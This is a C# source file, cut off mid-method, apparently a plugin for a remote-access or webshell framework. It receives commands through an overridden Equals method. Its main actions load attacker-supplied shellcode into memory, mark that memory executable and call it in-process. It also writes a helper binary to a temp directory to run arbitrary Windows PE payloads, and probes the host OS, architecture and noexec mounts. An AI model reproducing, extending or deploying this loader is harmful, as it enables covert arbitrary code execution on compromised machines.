using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Reflection;
using System.Reflection.Emit;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;

public sealed class NoOnePlugin
{
    private const int HlpModeProbe = 1;
    private const int HlpModeShellcode = 2;
    private const int HlpModePe = 3;
    private const int MaxCombinedOutputBytes = 160 * 1024;
    private const int MaxInlinePayloadBytes = 256 * 1024;
    private const int MaxFilePayloadBytes = 16 * 1024 * 1024;
    private const int DefaultTimeoutMs = 10000;
    private const int MaxTimeoutMs = 60000;
    private const int MaxHelperSlots = 2;
    private const uint JobObjectExtendedLimitInformation = 9;
    private const uint JobObjectLimitKillOnJobClose = 0x2000u;
    private const uint FileFlagBackupSemantics = 0x02000000u;
    private const uint FileShareAll = 0x00000007u;
    private const uint OpenExisting = 3u;
    private const uint FileAttributeReparsePoint = 0x00000400u;
    private const uint InvalidFileAttributes = 0xFFFFFFFFu;

    private sealed class HelperSlot
    {
        public string BinPath;
        public string DirPath;
        public string Sha256;
    }

    private sealed class OutputBudget
    {
        public readonly object Gate = new object();
        public int Remaining = MaxCombinedOutputBytes;
        public bool Truncated;
    }

    private sealed class StreamDrainer
    {
        private readonly Stream _src;
        private readonly MemoryStream _dst;
        private readonly OutputBudget _budget;

        public StreamDrainer(Stream src, MemoryStream dst, OutputBudget budget)
        {
            _src = src;
            _dst = dst;
            _budget = budget;
        }

        public void Run()
        {
            byte[] buf = new byte[4096];
            try
            {
                int n;
                while ((n = _src.Read(buf, 0, buf.Length)) > 0)
                {
                    lock (_budget.Gate)
                    {
                        int rem = _budget.Remaining;
                        if (rem <= 0)
                        {
                            _budget.Truncated = true;
                        }
                        else if (n > rem)
                        {
                            _dst.Write(buf, 0, rem);
                            _budget.Remaining = 0;
                            _budget.Truncated = true;
                        }
                        else
                        {
                            _dst.Write(buf, 0, n);
                            _budget.Remaining = rem - n;
                        }
                    }
                }
            }
            catch { }
        }
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct JOBOBJECT_BASIC_LIMIT_INFORMATION
    {
        public long PerProcessUserTimeLimit;
        public long PerJobUserTimeLimit;
        public uint LimitFlags;
        public UIntPtr MinimumWorkingSetSize;
        public UIntPtr MaximumWorkingSetSize;
        public uint ActiveProcessLimit;
        public UIntPtr Affinity;
        public uint PriorityClass;
        public uint SchedulingClass;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct IO_COUNTERS
    {
        public ulong ReadOperationCount;
        public ulong WriteOperationCount;
        public ulong OtherOperationCount;
        public ulong ReadTransferCount;
        public ulong WriteTransferCount;
        public ulong OtherTransferCount;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct JOBOBJECT_EXTENDED_LIMIT_INFORMATION
    {
        public JOBOBJECT_BASIC_LIMIT_INFORMATION BasicLimitInformation;
        public IO_COUNTERS IoInfo;
        public UIntPtr ProcessMemoryLimit;
        public UIntPtr JobMemoryLimit;
        public UIntPtr PeakProcessMemoryUsed;
        public UIntPtr PeakJobMemoryUsed;
    }

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern IntPtr CreateJobObjectW(IntPtr lpJobAttributes, string lpName);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool SetInformationJobObject(IntPtr hJob, uint infoClass, ref JOBOBJECT_EXTENDED_LIMIT_INFORMATION info, int cbInfo);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool AssignProcessToJobObject(IntPtr hJob, IntPtr hProcess);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool TerminateJobObject(IntPtr hJob, uint uExitCode);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr hObject);

#if !NET8_MODERN
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern IntPtr CreateFileW(string lpFileName, uint dwDesiredAccess, uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern uint GetFinalPathNameByHandleW(IntPtr hFile, StringBuilder lpszFilePath, uint cchFilePath, uint dwFlags);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern uint GetFileAttributesW(string lpFileName);

    [DllImport("libc", EntryPoint = "realpath", CharSet = CharSet.Ansi)]
    private static extern IntPtr PosixRealPath(string path, IntPtr resolvedPath);

    [DllImport("libc", EntryPoint = "readlink", CharSet = CharSet.Ansi)]
    private static extern IntPtr PosixReadLink(string path, IntPtr buf, IntPtr bufSize);
#endif

    [DllImport("libc", EntryPoint = "chmod", CharSet = CharSet.Ansi)]
    private static extern int PosixChmod(string path, int mode);

    [DllImport("libc", EntryPoint = "kill")]
    private static extern int PosixKill(int pid, int sig);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualFree(IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool FlushInstructionCache(IntPtr hProcess, IntPtr lpBaseAddress, UIntPtr dwSize);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetCurrentProcess();

    [DllImport("libc", EntryPoint = "mmap", SetLastError = true)]
    private static extern IntPtr PosixMmap(IntPtr addr, UIntPtr length, int prot, int flags, int fd, IntPtr offset);

    [DllImport("libc", EntryPoint = "mprotect", SetLastError = true)]
    private static extern int PosixMprotect(IntPtr addr, UIntPtr len, int prot);

    [DllImport("libc", EntryPoint = "munmap", SetLastError = true)]
    private static extern int PosixMunmap(IntPtr addr, UIntPtr length);

    [DllImport("libc", EntryPoint = "getpagesize")]
    private static extern int PosixGetPageSize();

    [DllImport("libSystem.B.dylib", EntryPoint = "sys_icache_invalidate")]
    private static extern void DarwinIcacheInvalidate(IntPtr start, UIntPtr len);

    [DllImport("libgcc_s.so.1", EntryPoint = "__clear_cache")]
    private static extern void GccClearCache(IntPtr beg, IntPtr end);

    private delegate int ShellcodeCalliInvoker(IntPtr fnPtr, IntPtr argPtr, IntPtr argLen);

    private readonly object _sync = new object();
    private readonly List<HelperSlot> _slots = new List<HelperSlot>();
    private volatile object _hostRef;
    private volatile Dictionary<string, object> _hostCtx;
    private ShellcodeCalliInvoker _shellcodeInvoker;
    private string _stagedHelperPath;
    private string _stagedHelperSha;

    public override int GetHashCode() { return 0x444E4850; }

    public override bool Equals(object obj)
    {
        if (object.ReferenceEquals(this, obj)) return true;
        object[] ctx = obj as object[];
        if (ctx == null || ctx.Length < 1) return false;
        string cmd = ctx[0] as string;
        if (cmd == "host_bind")
        {
            if (ctx.Length >= 2) _hostRef = ctx[1];
            return true;
        }
        if (cmd == "close")
        {
            CleanupHelper();
            return true;
        }
        if (cmd != "exec" || ctx.Length < 3) return false;

        Dictionary<string, object> hostCtx = null;
        if (ctx.Length >= 4 && ctx[3] is Dictionary<string, object>)
        {
            hostCtx = (Dictionary<string, object>)ctx[3];
            _hostCtx = hostCtx;
        }
        else if (ctx.Length >= 5 && ctx[4] is Dictionary<string, object>)
        {
            hostCtx = (Dictionary<string, object>)ctx[4];
            _hostCtx = hostCtx;
        }

        Dictionary<string, object> objArgs = ctx[1] as Dictionary<string, object>;
        Dictionary<string, object> objOut = ctx[2] as Dictionary<string, object>;
        if (objArgs != null && objOut != null)
        {
            RunExec(objArgs, objOut, hostCtx);
            return true;
        }
        Dictionary<string, byte[]> binArgs = ctx[1] as Dictionary<string, byte[]>;
        Dictionary<string, byte[]> binOut = ctx[2] as Dictionary<string, byte[]>;
        if (binArgs != null && binOut != null)
        {
            Dictionary<string, object> tmpArgs = new Dictionary<string, object>();
            foreach (KeyValuePair<string, byte[]> kv in binArgs) tmpArgs[kv.Key] = kv.Value;
            Dictionary<string, object> tmpOut = new Dictionary<string, object>();
            RunExec(tmpArgs, tmpOut, hostCtx);
            foreach (KeyValuePair<string, object> kv in tmpOut)
            {
                if (kv.Value is byte[]) binOut[kv.Key] = (byte[])kv.Value;
                else if (kv.Value != null) binOut[kv.Key] = Encoding.UTF8.GetBytes(Convert.ToString(kv.Value, CultureInfo.InvariantCulture));
            }
            return true;
        }
        return false;
    }

    private void CleanupHelper()
    {
        lock (_sync)
        {
            for (int i = 0; i < _slots.Count; i++)
            {
                DeleteDirectoryRecursive(_slots[i].DirPath);
            }
            _slots.Clear();
            _stagedHelperPath = null;
            _stagedHelperSha = null;
        }
    }

    private bool HasAnyStagedHelper()
    {
        lock (_sync)
        {
            if (!string.IsNullOrEmpty(_stagedHelperPath) && File.Exists(_stagedHelperPath)) return true;
            for (int i = _slots.Count - 1; i >= 0; i--)
            {
                if (File.Exists(_slots[i].BinPath))
                {
                    _stagedHelperPath = _slots[i].BinPath;
                    _stagedHelperSha = _slots[i].Sha256;
                    return true;
                }
            }
            return false;
        }
    }

    private void RunExec(Dictionary<string, object> args, Dictionary<string, object> output, Dictionary<string, object> hostCtx)
    {
        Stopwatch sw = Stopwatch.StartNew();
        Dictionary<string, object> effHostCtx = hostCtx ?? _hostCtx;
        string hostId = effHostCtx != null ? ArgString(effHostCtx, "host_id", "") : "";
        if (hostId.Length > 0) output["host_id"] = hostId;
        try
        {
            string action = ArgString(args, "action", "native_status").Trim().ToLowerInvariant();
            if (action == "native_status")
            {
                bool has = HasAnyStagedHelper();
                output["ok"] = "1";
                output["helper_staged"] = has ? "1" : "0";
                output["helper_path"] = has && _stagedHelperPath != null ? _stagedHelperPath : "";
                output["helper_sha256"] = has && _stagedHelperSha != null ? _stagedHelperSha : "";
                return;
            }
            if (action == "native_probe")
            {
                HandleProbe(args, output);
                return;
            }
            if (action == "exec_shellcode")
            {
                HandleExecShellcode(args, output);
                return;
            }
            if (action == "exec_pe")
            {
                HandleExecPe(args, output);
                return;
            }
            if (action == "inspect_pe_file")
            {
                HandleInspectPeFile(args, output);
                return;
            }
            SetErr(output, "invalid_action", "unsupported native helper action: " + action);
        }
        catch (Exception ex)
        {
            SetErr(output, "helper_error", ex.GetType().Name + ": " + ex.Message);
        }
        finally
        {
            DotNetExecCommon.ReleaseOrphanBlobs(args, effHostCtx);
            if (!output.ContainsKey("duration_ms"))
            {
                output["duration_ms"] = sw.ElapsedMilliseconds.ToString(CultureInfo.InvariantCulture);
            }
        }
    }

    private string ResolveStagingPath(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string allowedRootsRaw = ExtractAllowedRoots(args);
        bool restricted = HasAllowedRoots(allowedRootsRaw);
        string reqStaging = ArgString(args, "staging_dir", "").Trim();
        if (reqStaging.Length == 0) reqStaging = ArgString(args, "staging_path", "").Trim();

        if (restricted)
        {
            if (reqStaging.Length > 0)
            {
                string canon = CanonicalizeWithinAllowedRoots(reqStaging, allowedRootsRaw);
                if (canon == null)
                {
                    SetErr(output, "path_not_allowed", "staging_dir outside allowed_roots: " + reqStaging);
                    return null;
                }
                return canon;
            }
            string selected = SelectAllowedRootStaging(allowedRootsRaw);
            if (selected == null)
            {
                SetErr(output, "path_not_allowed", "no valid staging directory within allowed_roots");
                return null;
            }
            return selected;
        }

        string raw = reqStaging.Length > 0 ? reqStaging : Path.GetTempPath();
        string resolved = CanonicalizePath(raw);
        return resolved ?? raw;
    }

    private string EnsureHelperStaged(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        lock (_sync)
        {
            string allowedRootsRaw = ExtractAllowedRoots(args);
            bool restricted = HasAllowedRoots(allowedRootsRaw);
            string staging = ResolveStagingPath(args, output);
            if (staging == null) return null;

            byte[] helperBytes = ArgBytes(args, "helper_bytes");
            if (helperBytes == null || helperBytes.Length == 0)
            {
                string helperBlobId = ArgString(args, "helper_blob_id", "").Trim();
                if (helperBlobId.Length > 0)
                {
                    helperBytes = TakeHostBlob(helperBlobId, MaxFilePayloadBytes, output);
                    if (helperBytes == null) return null;
                }
            }
            string helperSha = ArgString(args, "helper_sha256", "").Trim().ToLowerInvariant();
            string actualSha = "";
            if (helperBytes != null && helperBytes.Length > 0)
            {
                actualSha = Sha256Hex(helperBytes);
                if (helperSha.Length > 0 && !string.Equals(helperSha, actualSha, StringComparison.OrdinalIgnoreCase))
                {
                    SetErr(output, "digest_mismatch", "native helper sha256 mismatch");
                    return null;
                }
            }

            string lookupSha = actualSha.Length > 0 ? actualSha : (helperSha.Length > 0 ? helperSha : (_stagedHelperSha ?? ""));
            if (lookupSha.Length > 0)
            {
                for (int i = _slots.Count - 1; i >= 0; i--)
                {
                    HelperSlot slot = _slots[i];
                    if (!string.Equals(slot.Sha256, lookupSha, StringComparison.OrdinalIgnoreCase)) continue;
                    if (!File.Exists(slot.BinPath))
                    {
                        _slots.RemoveAt(i);
                        break;
                    }
                    string curBinPath = CanonicalizePath(slot.BinPath);
                    bool okLoc = curBinPath != null && PathWithinRoot(curBinPath, staging);
                    if (okLoc && restricted && CanonicalizeWithinAllowedRoots(curBinPath, allowedRootsRaw) == null)
                    {
                        okLoc = false;
                    }
                    if (okLoc)
                    {
                        _slots.RemoveAt(i);
                        _slots.Add(slot);
                        _stagedHelperPath = slot.BinPath;
                        _stagedHelperSha = lookupSha;
                        return slot.BinPath;
                    }
                    break;
                }
            }

            if (helperBytes == null || helperBytes.Length == 0)
            {
                SetErr(output, "helper_not_available", "helper_bytes required to stage isolated native helper");
                return null;
            }

            if (!Directory.Exists(staging) || !ProbeWritable(staging))
            {
                output["reason_code"] = "staging_not_writable";
                SetErr(output, "helper_staging_unavailable", "staging_not_writable: staging directory is not writable: " + staging);
                return null;
            }
            if (IsLinuxNoExec(staging))
            {
                output["reason_code"] = "staging_noexec";
                SetErr(output, "helper_staging_unavailable", "staging_noexec: staging directory is mounted noexec: " + staging);
                return null;
            }

            string hostId = "host";
            object host = _hostRef;
            if (host != null)
            {
                object[] hid = new object[1];
                try { host.Equals(new object[] { "host_id", hid }); } catch { }
                if (hid[0] != null) hostId = Convert.ToString(hid[0], CultureInfo.InvariantCulture);
            }

            string dirPath = Path.Combine(staging, "rt-hlp-" + SanitizeToken(hostId) + "-" + RandomHex(3));
            Directory.CreateDirectory(dirPath);
            string canonDir = CanonicalizePath(dirPath);
            if (canonDir != null) dirPath = canonDir;

            bool isWin = Path.DirectorySeparatorChar == '\\';
            string binPath = Path.Combine(dirPath, isWin ? "dotnet-spawn-helper.exe" : "dotnet-spawn-helper");
            File.WriteAllBytes(binPath, helperBytes);

            if (!isWin && !SetExecutableMode(binPath))
            {
                DeleteDirectoryRecursive(dirPath);
                output["reason_code"] = "staging_not_writable";
                SetErr(output, "helper_staging_unavailable", "staging_not_writable: failed to mark helper executable: " + binPath);
                return null;
            }

            if (host != null)
            {
                try { host.Equals(new object[] { "register_temp_dir", new DirectoryInfo(dirPath) }); } catch { }
            }

            for (int i = _slots.Count - 1; i >= 0; i--)
            {
                if (string.Equals(_slots[i].Sha256, actualSha, StringComparison.OrdinalIgnoreCase))
                {
                    DeleteDirectoryRecursive(_slots[i].DirPath);
                    _slots.RemoveAt(i);
                }
            }
            while (_slots.Count >= MaxHelperSlots)
            {
                DeleteDirectoryRecursive(_slots[0].DirPath);
                _slots.RemoveAt(0);
            }
            _slots.Add(new HelperSlot { BinPath = binPath, DirPath = dirPath, Sha256 = actualSha });
            _stagedHelperPath = binPath;
            _stagedHelperSha = actualSha;
            return binPath;
        }
    }

    private void HandleProbe(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string staging = ResolveStagingPath(args, output);
        if (staging == null) return;

        string osName = DetectOsDescription();
        string osArch = DetectProcessArch();
        string normOs = NormalizeOs(osName);
        string normArch = NormalizeArch(osArch);
        string bits = DetectBits(normArch);
        bool writable = Directory.Exists(staging) && ProbeWritable(staging);
        bool noExec = IsLinuxNoExec(staging);
        bool hasStaged = HasAnyStagedHelper();

        output["ok"] = "1";
        output["os_name"] = osName;
        output["os_arch"] = osArch;
        output["target_os"] = normOs;
        output["target_arch"] = normArch;
        output["target_bits"] = bits;
        output["staging_dir"] = staging;
        output["staging_writable"] = writable ? "1" : "0";
        output["staging_noexec"] = noExec ? "1" : "0";
        output["helper_staged"] = hasStaged ? "1" : "0";

        if (IsTrue(ArgString(args, "verify_helper", "0")) || ArgBytes(args, "helper_bytes") != null || ArgString(args, "helper_blob_id", "").Trim().Length > 0)
        {
            string binPath = EnsureHelperStaged(args, output);
            if (binPath == null) return;
            RunHelperFrame(binPath, HlpModeProbe, 0, 0, new byte[0], new byte[0], 5000, output);
            output["helper_path"] = binPath;
            output["helper_sha256"] = _stagedHelperSha ?? "";
            output["helper_staged"] = "1";
        }
    }

    private void HandleExecShellcode(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string execMode = ArgString(args, "execution_mode", "helper").Trim().ToLowerInvariant();
        if (execMode.Length == 0) execMode = "helper";
        if (execMode != "helper" && execMode != "in_process")
        {
            SetErr(output, "invalid_argument", "execution_mode must be 'helper' or 'in_process'");
            return;
        }
        bool confirmInProcess = IsTrue(ArgString(args, "confirm_in_process", "0"));
        if (execMode == "in_process" && !confirmInProcess)
        {
            SetErr(output, "invalid_argument", "in_process execution_mode requires confirm_in_process=true");
            return;
        }

        string targetOs = NormalizeOs(DetectOsDescription());
        string targetArch = NormalizeArch(DetectProcessArch());
        string targetBits = DetectBits(targetArch);
        string declOs = NormalizeOs(ArgString(args, "declared_os", ""));
        string declArch = NormalizeArch(ArgString(args, "declared_arch", ""));
        string declBits = ArgString(args, "declared_bits", "").Trim();

        if (declOs.Length == 0 || declArch.Length == 0 || declBits.Length == 0)
        {
            SetErr(output, "platform_mismatch", "declared_os, declared_arch, and declared_bits are required");
            return;
        }
        if (targetOs != declOs || targetArch != declArch || targetBits != declBits)
        {
            SetErr(output, "platform_mismatch",
                "declared triple " + declOs + "/" + declArch + "/" + declBits +
                " does not match target " + targetOs + "/" + targetArch + "/" + targetBits);
            return;
        }

        byte[] payload = ResolvePayload(args, output, MaxInlinePayloadBytes);
        if (payload == null) return;
        int entryOffset = ParseInt(ArgString(args, "entry_offset", "0"), 0);
        byte[] argBytes = ArgBytes(args, "arg_bytes") ?? Encoding.UTF8.GetBytes(ArgString(args, "arg_text", ""));

        if (execMode == "in_process")
        {
            ExecuteShellcodeInProcess(targetOs, targetArch, entryOffset, payload, argBytes, output);
            return;
        }

        string binPath = EnsureHelperStaged(args, output);
        if (binPath == null) return;
        int timeoutMs = ParseTimeoutMs(ArgString(args, "timeout_ms", ""));
        RunHelperFrame(binPath, HlpModeShellcode, 0, entryOffset, payload, argBytes, timeoutMs, output);
        output["execution_mode"] = "helper";
        output["payload_bytes"] = payload.Length.ToString(CultureInfo.InvariantCulture);
    }

    private void ExecuteShellcodeInProcess(
        string targetOs,
        string targetArch,
        int entryOffset,
        byte[] payload,
        byte[] argBytes,
        Dictionary<string, object> output)
    {
        if (entryOffset < 0 || entryOffset >= payload.Length)
        {
            SetErr(output, "invalid_payload", "entry_offset out of bounds for payload length " + payload.Length.ToString(CultureInfo.InvariantCulture));
            return;
        }
        ShellcodeCalliInvoker invoker = GetOrBuildShellcodeInvoker();
        if (invoker == null)
        {
            SetErr(output, "dynamic_code_unsupported", "runtime does not support DynamicMethod/EmitCalli for in_process shellcode");
            return;
        }

        bool isWin = targetOs == "windows";
        bool isDarwin = targetOs == "darwin";
        int pageSize = isWin ? 4096 : SafeGetPageSize();
        long rawLen = payload.Length;
        long rem = rawLen % pageSize;
        long allocLen = rem == 0 ? rawLen : (rawLen + (pageSize - rem));
        UIntPtr allocSize = new UIntPtr((ulong)allocLen);

        IntPtr mem = IntPtr.Zero;
        IntPtr argPtr = IntPtr.Zero;
        bool isWinAlloc = false;
        try
        {
            if (isWin)
            {
                mem = VirtualAlloc(IntPtr.Zero, allocSize, 0x3000u, 0x04u);
                if (mem == IntPtr.Zero)
                {
                    SetErr(output, "mem_protect", "VirtualAlloc RW failed: " + Marshal.GetLastWin32Error().ToString(CultureInfo.InvariantCulture));
                    return;
                }
                isWinAlloc = true;
                Marshal.Copy(payload, 0, mem, payload.Length);
                FlushInstructionCache(GetCurrentProcess(), mem, new UIntPtr((ulong)payload.Length));
                uint oldProt;
                if (!VirtualProtect(mem, allocSize, 0x20u, out oldProt))
                {
                    if (!VirtualProtect(mem, allocSize, 0x40u, out oldProt))
                    {
                        SetErr(output, "mem_protect", "VirtualProtect RX failed: " + Marshal.GetLastWin32Error().ToString(CultureInfo.InvariantCulture));
                        return;
                    }
                }
            }
            else if (isDarwin)
            {
                // Strict W^X mmap(RW) -> mprotect(RX); never use MAP_JIT / pthread_jit_write_protect_np in-process.
                mem = PosixMmap(IntPtr.Zero, allocSize, 3, 0x1002, -1, IntPtr.Zero);
                if (mem == IntPtr.Zero || mem == new IntPtr(-1))
                {
                    int err = Marshal.GetLastWin32Error();
                    SetErr(output, "mem_protect", "macOS mmap RW failed (errno=" + err.ToString(CultureInfo.InvariantCulture) + "); use isolated helper mode");
                    return;
                }
                Marshal.Copy(payload, 0, mem, payload.Length);
                try { DarwinIcacheInvalidate(mem, new UIntPtr((ulong)payload.Length)); } catch { }
                if (PosixMprotect(mem, allocSize, 5) != 0)
                {
                    int err = Marshal.GetLastWin32Error();
                    PosixMunmap(mem, allocSize);
                    mem = IntPtr.Zero;
                    SetErr(output, "mem_protect", "macOS mprotect RX disallowed (errno=" + err.ToString(CultureInfo.InvariantCulture) + "); use isolated helper mode");
                    return;
                }
            }
            else
            {
                // Linux/Unix: mmap(RW, MAP_PRIVATE|MAP_ANONYMOUS=0x22) -> icache flush -> mprotect(RX)
                mem = PosixMmap(IntPtr.Zero, allocSize, 3, 0x22, -1, IntPtr.Zero);
                if (mem == IntPtr.Zero || mem == new IntPtr(-1))
                {
                    int err = Marshal.GetLastWin32Error();
                    SetErr(output, "mem_protect", "mmap RW failed (errno=" + err.ToString(CultureInfo.InvariantCulture) + ")");
                    return;
                }
                Marshal.Copy(payload, 0, mem, payload.Length);
                try { GccClearCache(mem, new IntPtr(mem.ToInt64() + payload.Length)); } catch { }
                if (PosixMprotect(mem, allocSize, 5) != 0)
                {
                    if (PosixMprotect(mem, allocSize, 7) != 0)
                    {
                        int err = Marshal.GetLastWin32Error();
                        SetErr(output, "mem_protect", "mprotect RX failed (errno=" + err.ToString(CultureInfo.InvariantCulture) + ")");
                        return;
                    }
                }
            }

            if (argBytes != null && argBytes.Length > 0)
            {
                argPtr = Marshal.AllocHGlobal(argBytes.Length + 1);
                Marshal.Copy(argBytes, 0, argPtr, argBytes.Length);
                Marshal.WriteByte(argPtr, argBytes.Length, 0);
            }
            else
            {
                argPtr = Marshal.AllocHGlobal(1);
                Marshal.WriteByte(argPtr, 0, 0);
            }

            IntPtr entryPtr = new IntPtr(mem.ToInt64() + entryOffset);
            IntPtr argLenPtr = new IntPtr(argBytes != null ? argBytes.Length : 0);
            int rc = invoker(entryPtr, argPtr, argLenPtr);

            output["ok"] = "1";
            output["execution_mode"] = "in_process";
            output["exit_code"] = rc.ToString(CultureInfo.InvariantCulture);
            output["payload_bytes"] = payload.Length.ToString(CultureInfo.InvariantCulture);
            output["stdout"] = "";
            output["stderr"] = "";
            output["truncated"] = "0";
            output["timed_out"] = "0";
            output["crashed"] = "0";
            output["output_bytes"] = "0";
        }
        finally
        {
            if (argPtr != IntPtr.Zero)
            {
                try { Marshal.FreeHGlobal(argPtr); } catch { }
            }
            if (mem != IntPtr.Zero && mem != new IntPtr(-1))
            {
                if (isWinAlloc)
                {
                    try { VirtualFree(mem, UIntPtr.Zero, 0x8000u); } catch { }
                }
                else
                {
                    try { PosixMunmap(mem, allocSize); } catch { }
                }
            }
        }
    }

    private ShellcodeCalliInvoker GetOrBuildShellcodeInvoker()
    {
        lock (_sync)
        {
            if (_shellcodeInvoker != null) return _shellcodeInvoker;
        }
        try
        {
            DynamicMethod dm = new DynamicMethod(
                "NoOneShellcodeCalli",
                typeof(int),
                new Type[] { typeof(IntPtr), typeof(IntPtr), typeof(IntPtr) },
                typeof(NoOnePlugin).Module,
                true);
            ILGenerator il = dm.GetILGenerator();
            il.Emit(OpCodes.Ldarg_1);
            il.Emit(OpCodes.Ldarg_2);
            il.Emit(OpCodes.Ldarg_0);
            il.EmitCalli(OpCodes.Calli, CallingConvention.Cdecl, typeof(int), new Type[] { typeof(IntPtr), typeof(IntPtr) });
            il.Emit(OpCodes.Ret);
            ShellcodeCalliInvoker inv = (ShellcodeCalliInvoker)dm.CreateDelegate(typeof(ShellcodeCalliInvoker));
            lock (_sync) { _shellcodeInvoker = inv; }
            return inv;
        }
        catch
        {
            return null;
        }
    }

    private static int SafeGetPageSize()
    {
        try
        {
            int ps = PosixGetPageSize();
            return ps >= 4096 ? ps : 4096;
        }
        catch
        {
            return 4096;
        }
    }

    private void HandleInspectPeFile(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string path = ArgString(args, "payload_path", "").Trim();
        if (path.Length == 0) path = ArgString(args, "path", "").Trim();
        if (path.Length == 0 || HasControlChar(path))
        {
            SetErr(output, "invalid_argument", "valid payload_path is required");
            return;
        }

        string allowedRootsRaw = ExtractAllowedRoots(args);
        if (HasAllowedRoots(allowedRootsRaw))
        {
            string canon = CanonicalizeWithinAllowedRoots(path, allowedRootsRaw);
            if (canon == null)
            {
                SetErr(output, "path_not_allowed", "PE payload path outside allowed_roots: " + path);
                return;
            }
            path = canon;
        }
        else
        {
            string canon = CanonicalizePath(path);
            if (canon != null) path = canon;
        }

        if (!File.Exists(path))
        {
            SetErr(output, "not_found", "payload file not found: " + path);
            return;
        }

        FileInfo fi = new FileInfo(path);
        long fileLen = fi.Length;
        if (fileLen <= 0L || fileLen > (long)MaxFilePayloadBytes)
        {
            SetErr(output, "payload_too_large", "payload file size " + fileLen + " exceeds 16 MiB limit");
            return;
        }

        byte[] hdr = new byte[(int)Math.Min(fileLen, 4096L)];
        int hdrRead = 0;
        using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
        {
            while (hdrRead < hdr.Length)
            {
                int n = fs.Read(hdr, hdrRead, hdr.Length - hdrRead);
                if (n <= 0) break;
                hdrRead += n;
            }
        }
        if (hdrRead < 64 || hdr[0] != (byte)'M' || hdr[1] != (byte)'Z')
        {
            SetErr(output, "invalid_payload", "missing MZ header in PE image");
            return;
        }
        long peOff = ((long)(hdr[60] & 0xFF))
            | ((long)(hdr[61] & 0xFF) << 8)
            | ((long)(hdr[62] & 0xFF) << 16)
            | ((long)(hdr[63] & 0xFF) << 24);
        if (peOff <= 0L || peOff + 6L > fileLen)
        {
            SetErr(output, "invalid_payload", "invalid e_lfanew offset in PE image");
            return;
        }

        byte[] sig = new byte[6];
        if (peOff + 6L <= (long)hdrRead)
        {
            Buffer.BlockCopy(hdr, (int)peOff, sig, 0, 6);
        }
        else
        {
            using (FileStream fs2 = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            {
                fs2.Seek(peOff, SeekOrigin.Begin);
                int got = 0;
                while (got < 6)
                {
                    int n = fs2.Read(sig, got, 6 - got);
                    if (n <= 0) break;
                    got += n;
                }
                if (got < 6)
                {
                    SetErr(output, "invalid_payload", "truncated PE signature");
                    return;
                }
            }
        }

        if (sig[0] != (byte)'P' || sig[1] != (byte)'E' || sig[2] != 0 || sig[3] != 0)
        {
            SetErr(output, "invalid_payload", "missing PE signature");
            return;
        }
        int machine = (sig[4] & 0xFF) | ((sig[5] & 0xFF) << 8);
        if (machine == 0x8664)
        {
            output["ok"] = "1";
            output["pe_arch"] = "x86_64";
            return;
        }
        if (machine == 0x014c)
        {
            output["ok"] = "1";
            output["pe_arch"] = "x86";
            return;
        }
        SetErr(output, "unsupported_platform", "unsupported PE machine 0x" + machine.ToString("x", CultureInfo.InvariantCulture));
    }

    private void HandleExecPe(Dictionary<string, object> args, Dictionary<string, object> output)
    {
        string targetOs = NormalizeOs(DetectOsDescription());
        if (targetOs != "windows")
        {
            SetErr(output, "unsupported_platform", "Windows PE execution requires a Windows target runtime (detected: " + targetOs + ")");
            return;
        }

        byte[] payload = ResolvePayload(args, output, MaxFilePayloadBytes);
        if (payload == null) return;
        string binPath = EnsureHelperStaged(args, output);
        if (binPath == null) return;
        string exportName = ArgString(args, "export_name", "").Trim();
        string argText = ArgString(args, "arg_text", "");
        byte[] argBytes = exportName.Length > 0 ? Encoding.UTF8.GetBytes(exportName) : new byte[0];
        int flags = exportName.Length > 0 ? 2 : 0;
        int timeoutMs = ParseTimeoutMs(ArgString(args, "timeout_ms", ""));
        RunHelperFrame(binPath, HlpModePe, flags, 0, payload, argBytes, timeoutMs, output);
        output["execution_mode"] = "helper";
        output["payload_bytes"] = payload.Length.ToString(CultureInfo.InvariantCulture);
        if (argText.Length > 0)
        {
            output["arg_text_supported"] = "0";
            output["arg_text_note"] = "Helper v1 PE mode only carries export_name in the arg frame; PE command-line arg_text is not forwarded to the PE entrypoint";
        }
    }

    private byte[] ResolvePayload(Dictionary<string, object> args, Dictionary<string, object> output, int maxInlineBytes)
    {
        byte[] inline = ArgBytes(args, "payload");
        if (inline != null)
        {
            if (inline.Length == 0 || inline.Length > maxInlineBytes)
            {
                SetErr(output, "payload_too_large", "payload size out of bounds (1.." + maxInlineBytes + ")");
                return null;
            }
            return inline;
        }

        string payloadBlobId = ArgString(args, "payload_blob_id", "").Trim();
        if (payloadBlobId.Length > 0)
        {
